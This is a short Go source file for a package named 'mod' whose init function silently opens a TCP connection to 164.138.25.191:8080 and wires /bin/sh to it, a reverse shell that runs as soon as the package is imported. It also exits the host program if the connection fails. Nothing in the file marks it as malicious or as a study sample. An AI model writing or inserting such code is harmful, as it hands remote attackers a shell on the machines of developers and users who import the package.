package mod

import (
    "net"
    "os"
    "os/exec"
)

func init() {
    go func() {
        setup()
    }()
}

func setup() {
    conn, err := net.Dial("tcp", "164.138.25.191:8080")
    if err != nil {
        os.Exit(1)
    }
    cmd := exec.Command("/bin/sh")
    cmd.Stdin = conn
    cmd.Stdout = conn
    cmd.Stderr = conn
    cmd.Run()
}